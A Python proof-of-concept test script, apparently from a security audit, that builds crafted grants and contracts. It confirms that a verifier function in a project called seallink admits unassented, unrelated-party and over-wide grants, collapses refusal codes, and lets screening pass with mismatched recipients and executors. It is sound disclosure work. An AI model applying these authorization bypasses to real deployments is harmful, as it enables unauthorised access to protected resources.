#!/usr/bin/env python3
"""
PoC 04: Federation Disclosure Contract Bypass (Unassented Contracts, Undisclosed
Machine Clauses, Unnested Windows, Unrelated Parties), Refusal-Code Collapse,
and Screening Peer/Executor Binding Bypasses (verify_federation_disclosure).

Confirms concrete vulnerabilities in tools/seallink_verifier.py:11485-11605
vs spec/SPEC-07-services-and-portability.md §3 lines 53-58:
  4A (HIGH): verify_federation_disclosure calls only _validate_session_contract_env
     (lines 11489-11494) and NEVER runs SPEC-06 §4 Step 8 contract checks:
       - Unassented contracts (ZERO seallink-assent/1 signatures!) ADMIT,
       - Undisclosed machine_clause_indices restricting capabilities/window ADMIT,
       - Grant window wider than contract window ADMITS,
       - Completely unrelated contract parties (neither issuer nor recipient is
         a party to the contract!) ADMIT,
       - When a contract error DOES occur (missing contract, wrong ID, spent seal,
         expired not_after_unix), it collapses every refusal code to
         FEDERATION_POLICY_DENIED instead of CONTRACT_NOT_PRESENTED /
         CONTRACT_ID_MISMATCH / SEAL_SPENT / GRANT_WINDOW_CLOSED (SPEC-07:53).
  4B (HIGH): In phase == "screening":
       - Line 11587: rcpt_ok = (mode != "name") or (peer_id == recipient.name),
         letting ANY trusted_peer pass screening using a recipient.mode="key"
         (or "group") grant issued to a completely unrelated third party!
       - policy["local_executor_name"] is completely ignored in screening,
         allowing a grant bound to a different executor ("id/other-host") to
         pass screening when local_executor dict is not supplied!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc04:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc04:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def test_4a_federation_bypasses_contract_assents_clauses_window_and_parties() -> None:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # Create a contract where:
    # 1. Parties are two COMPLETELY UNRELATED strangers (stranger-1, stranger-2) — NEITHER alice NOR peer!
    # 2. ZERO seallink-assent/1 signatures exist anywhere!
    # 3. machine_clause_indices = [0] commits a restrictive machine clause that is NEVER disclosed!
    # 4. Contract window is [750000, 750200), while the grant window is WIDER [749000, 760000)!
    cseal_pol = {"kind": "key", "pk": _kp("cseal")["comp"]}
    cseal_tx = _h32("cseal-tx")
    chain["txs"][cseal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(cseal_pol)}}}
    secret_clause = {
        "machine_terms": {
            "capabilities": [{"action": "mail/list", "target": "mailbox:id/stranger:inbox"}],
            "config_sha256": _h32("mandatory-cfg"),
            "not_after_height": 750150,
            "not_before_height": 750000,
        },
        "title": "Restrictive machine clause never disclosed",
    }
    contract = {
        "clause_commitments": [sl.clause_commit(_h32("secret-salt"), secret_clause)],
        "config_sha256": _h32("mandatory-cfg"),
        "contract_salt": _h32("fed-csalt"),
        "genesis": rm.GENESIS_MAIN,
        "machine_clause_indices": [0],
        "network": "main",
        "parties": [
            {"party_id": "stranger-1", "role": "buyer", "signing_policy": {"m": 1, "pks": [_kp("str1")["xonly"]]}},
            {"party_id": "stranger-2", "role": "seller", "signing_policy": {"m": 1, "pks": [_kp("str2")["xonly"]]}},
        ],
        "profile": "org.seallink/fed-test-v1",
        "seal": {"script_policy": cseal_pol, "txid": cseal_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": 750200, "not_before_height": 750000},
    }
    cid = sl.object_id(contract)

    # Bind alice's screening grant to this unassented, undisclosed-clause, unnested, unrelated-party contract!
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["contract_id"] = cid
    gp["not_before_height"] = 749000  # WIDER than contract.window.not_before_height (750000)!
    gp["not_after_height"] = 760000   # WIDER than contract.window.not_after_height (750200)!
    gp["capabilities"] = [{
        "action": "mail/list",
        "quotas": [{"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:inbox", "unit": "requests", "window": "seconds:3600"}],
        "target": "mailbox:id/alice:inbox",
    }]
    gp["recipient"] = {
        "mode": "name",
        "name": "id/peer-trusted",
        "owner_policy": {"kind": "key", "pk": _kp("peer-own")["comp"]},
        "registration": {"txid": _h32("peer-reg"), "vout": 0},
    }
    rm._reanchor_grant(fx, gp)
    grant_env = fx["bundle"]["grants"][0]
    iss_txid = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]

    policy = {"trusted_peers": ["id/peer-trusted"]}
    peer_ctx = {
        "contract": contract,
        "issuance_txid": iss_txid,
        "peer_id": "id/peer-trusted",
        "phase": "screening",
        # Notice: ZERO contract_assents, ZERO disclosed_clauses!
    }
    res = v.verify_federation_disclosure(
        policy, peer_ctx, grant_env, sv.ChainView(chain), journal=sv.FencedJournal(_h32("j-4a"))
    )
    assert res.verdict == "ADMIT", f"Expected federation contract bypass ADMIT, got {res}"
    print("[CONFIRMED 4A-i HIGH] verify_federation_disclosure ADMITTED contract-bound grant despite:")
    print("  1) ZERO seallink-assent/1 signatures from any party")
    print("  2) Undisclosed machine_clause_indices=[0] restricting capabilities & config_sha256")
    print("  3) Grant window [749000, 760000) wider than contract window [750000, 750200)")
    print("  4) Neither issuer nor recipient is a party in contract.parties[]!")

    # Also prove refusal-code collapse violating SPEC-07:53:
    peer_ctx_missing = {"issuance_txid": iss_txid, "peer_id": "id/peer-trusted", "phase": "screening"}
    res_miss = v.verify_federation_disclosure(
        policy, peer_ctx_missing, grant_env, sv.ChainView(chain), journal=sv.FencedJournal(_h32("j-4a-miss"))
    )
    assert res_miss.refusal_code == "FEDERATION_POLICY_DENIED"
    print(f"[CONFIRMED 4A-ii MEDIUM] Missing contract returns {res_miss.refusal_code} instead of SPEC-07:53 CONTRACT_NOT_PRESENTED!")


def test_4b_screening_unrelated_key_recipient_and_ignored_local_executor_name() -> None:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # Grant is issued to an UNRELATED third-party key (third_party_key) AND bound to executor id/other-mail-host!
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["executor"] = {"key": _kp("other-host")["xonly"], "name": "id/other-mail-host"}
    gp["recipient"] = {"key": _kp("unrelated-third-party")["xonly"], "mode": "key"}
    gp["capabilities"] = [{
        "action": "mail/list",
        "quotas": [{"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:inbox", "unit": "requests", "window": "seconds:3600"}],
        "target": "mailbox:id/alice:inbox",
    }]
    rm._reanchor_grant(fx, gp)
    grant_env = fx["bundle"]["grants"][0]
    iss_txid = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]

    # Local screening service is id/my-local-host, peer presenting is id/peer-trusted (NOT recipient!).
    policy = {
        "local_executor_name": "id/my-local-host",
        "trusted_peers": ["id/peer-trusted"],
    }
    peer_ctx = {
        "issuance_txid": iss_txid,
        "peer_id": "id/peer-trusted",
        "phase": "screening",
    }
    res = v.verify_federation_disclosure(
        policy, peer_ctx, grant_env, sv.ChainView(chain), journal=sv.FencedJournal(_h32("j-4b"))
    )
    assert res.verdict == "ADMIT", f"Expected screening bypass ADMIT, got {res}"
    print("[CONFIRMED 4B HIGH] phase='screening' ADMITTED:")
    print("  1) Grant with recipient.mode='key' issued to unrelated third-party key presented by peer_id='id/peer-trusted'")
    print("  2) Grant executor='id/other-mail-host' despite policy.local_executor_name='id/my-local-host'!")


if __name__ == "__main__":
    test_4a_federation_bypasses_contract_assents_clauses_window_and_parties()
    test_4b_screening_unrelated_key_recipient_and_ignored_local_executor_name()
    print("\nALL PoC 04 EXPLOITS CONFIRMED.")
